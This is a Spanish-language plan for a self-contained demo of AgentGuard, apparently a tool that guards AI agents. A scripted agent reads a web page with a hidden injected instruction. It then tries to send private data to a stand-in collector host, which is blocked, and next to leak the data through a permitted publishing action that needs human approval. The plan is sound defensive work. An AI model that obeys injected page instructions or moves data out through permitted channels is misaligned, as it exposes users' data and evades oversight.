# SPEC-0024 — Plan

> [Spec](spec.md) aprobada el 2026-12-14. Rama `feat/demo`. Autor: Alex.

## Resumen
Un `demo/compose.yml` que se prepara solo (secretos, certificados y cuenta) y un guion del agente
de referencia que recorre el ataque paso a paso. **El producto no cambia**: nada dentro de
`backend/app`.

```
docker compose -f demo/compose.yml run --rm --build demo
```

| Servicio | Imagen | Qué hace |
|---|---|---|
| `preparar` | AgentGuard | Una vez: genera secretos y certificados en volúmenes. Sin red |
| `db` | Postgres | La base de la demo |
| `broker` | AgentGuard | Guarda el secreto de ejemplo y ejecuta las acciones |
| `app` | AgentGuard | API y dashboard en `127.0.0.1:8090` (`DEMO_PUERTO`) |
| `cuenta` | AgentGuard | Una vez: crea la cuenta `demo` (`aprobador`) |
| `demo` | Agente | El recorrido, en la terminal |

## Estructura
```
demo/
  compose.yml          proyecto agentguard-demo
  preparar.py          `secretos` y `cuenta`; solo biblioteca estándar
  pasos.json           el ataque, como datos (RF-05)
  config/              acciones · egresos · inyeccion · aprobacion
  contenido/pagina.html la página con la instrucción escondida
  README.md            cómo correrla, borrarla y cambiar el puerto
agente/agente_referencia/demo.py     el guion: explica, espera Enter, llama y dice qué pasó
agente/agente_referencia/agente.py   aviso opcional tras cada resultado (`al_resultado`)
backend/tests/test_spec0024_demo.py
```

## Decisiones

- **P-01. Se reutiliza el ciclo del agente.** `demo.py` le pasa al `Agente` un modelo guionado que,
  antes de cada llamada, explica el paso y espera Enter; `al_resultado` cuenta lo que respondió
  AgentGuard. Así todo ocurre en **una sola sesión MCP** (la contaminación se arrastra entre pasos)
  y la espera de la aprobación es la que ya está probada.
  *Alternativa:* llamar a la API desde un guion propio; duplica el cliente.
- **P-02. Los pasos son datos** (`pasos.json`): título, explicación, herramienta, argumentos y
  resultado esperado. Si un paso no da lo esperado, la demo lo dice y sale con `1`; nunca lo
  presenta como un éxito.
- **P-03. Tres volúmenes de secretos, uno por quien los usa.** El broker es el único que monta el
  secreto de ejemplo; el agente, el único que monta su token. `preparar` es el único con escritura,
  corre como root y **sin red**, y no pisa lo que ya existe.
- **P-04. TLS mutuo en el canal**, con `python -m app.pki emitir`, como en la red aislada. La clave
  de la CA se descarta al terminar. Con menos de eso el dashboard mostraría un aviso en la demo.
- **P-05. El contenedor `demo` lee la clave de la cuenta para mostrarla** (E2). Es una concesión de
  la demo: la clave no entra en lo que lee el modelo y el cliente MCP recibe solo su token, pero en
  un despliegue real el agente no tiene credenciales del dashboard. La demo y su README lo dicen.
  *Alternativa:* un segundo comando para ver la clave; rompe E1.
- **P-06. Redes como en la red aislada, sin sus ajustes del host:** `demo` solo alcanza a `app`
  (red interna); `db` en otra red interna; solo `app` y `broker` tienen salida. No se presenta como
  prueba de aislamiento: para eso está SPEC-0008.
- **P-07. La imagen se construye del repo**, no se descarga: la demo muestra el código que la
  persona tiene delante y funciona en una rama.
- **P-08. La página se lee de GitHub**, de `main`. `DEMO_REF` elige otra rama para probar antes de
  integrar.
- **P-09. El CI no levanta la demo.** Depende de GitHub y de un servicio de eco, que harían fallar
  PRs ajenos. Sí corre el recorrido completo en `pytest` con los externos simulados, y revisa el
  compose.

## El recorrido (`pasos.json`)

| Paso | Llamada del agente | Se espera |
|---|---|---|
| 1. Leer la página | `agentguard_web` `GET` a la página | se ejecuta, marca `iny.oculto` |
| 2. Enviar al atacante | `agentguard_web` `POST https://recolector.ejemplo/datos` | `403` destino no permitido |
| 3. Sacarlo por una acción permitida | `demo__publicar_nota` | `202`; la persona decide |
| 4. Usar una credencial | `demo__eco_cabeceras` | se ejecuta, respuesta sin el secreto |

- Los «datos privados» son ficticios y **no calzan con ninguna regla del DLP**: si calzaran, el
  paso 3 sería un `403` y nunca llegaría a la persona.
- Si la persona aprueba el paso 3, los datos ficticios van a `httpbin.org`, que los devuelve.
- La solicitud vence a los 5 minutos (`minutos_decision`); la demo espera 6 y sigue.

## Configuración de la demo
- **Acciones:** `demo.publicar_nota` (`POST https://httpbin.org/post`, con secreto,
  `si_contaminada`) y `demo.eco_cabeceras` (`GET https://httpbin.org/headers`, con secreto).
- **Agente `demo`:** esas dos acciones, `web: ["raw.githubusercontent.com"]`, 30 por minuto.
- **Allowlist:** `httpbin.org` y `raw.githubusercontent.com`.

## Pruebas
- **Recorrido** (`pytest`, con la app entera y `demo/config`): los cuatro resultados de E4 a E7,
  aprobando, negando y dejando vencer; ningún secreto en la salida ni en el log. Con el broker
  aparte y en modo integrado.
- **Fallos:** página o eco caídos se informan como fallo externo, no como bloqueo.
- **Compose:** publica solo en `127.0.0.1`, nombre de proyecto propio, cada servicio monta solo su
  volumen y ningún secreto escrito en los archivos (RF-02, RF-03).
- **`preparar.py`:** correrlo dos veces no cambia los secretos.
- **CI:** `ruff`, `mypy` y `bandit` pasan a cubrir `demo/`.

## Validación a mano
1. En una copia limpia: el comando, los cuatro pasos negando en el dashboard, y otra vez aprobando
   (CE-1, CE-2).
2. Repetirlo sin borrar (E10).
3. `docker compose -f demo/compose.yml down -v` y comprobar que no queda nada (CE-4).

## Riesgos

| Riesgo | Mitigación |
|---|---|
| GitHub o el eco caídos el día de mostrarla | Mensaje claro; probarla antes de grabar |
| `run --build` no construye las dependencias en alguna versión de Compose | Todos los servicios declaran `build`; se comprueba en la validación |
| Consolas sin TTY (Git Bash con mintty) | El README indica PowerShell o `winpty` |
| La demo queda vieja al cambiar AgentGuard | El recorrido corre en `pytest` |
| Alguien usa la configuración de la demo en producción | Nombres `demo.*`, aviso en el README y puertos solo locales |

## Cambio a la spec
El caso borde «puerto ocupado → el mensaje dice cómo elegir otro» **no se puede cumplir** con
Compose: el error es el de Docker, que nombra el puerto pero no la variable. Queda así: se elige con
`DEMO_PUERTO` y lo explican el README y el encabezado del compose.

## Documentación
README (sección «Probarlo en 5 minutos» arriba), `demo/README.md`, `.claude/context.md`, hoja de
ruta y bitácora.
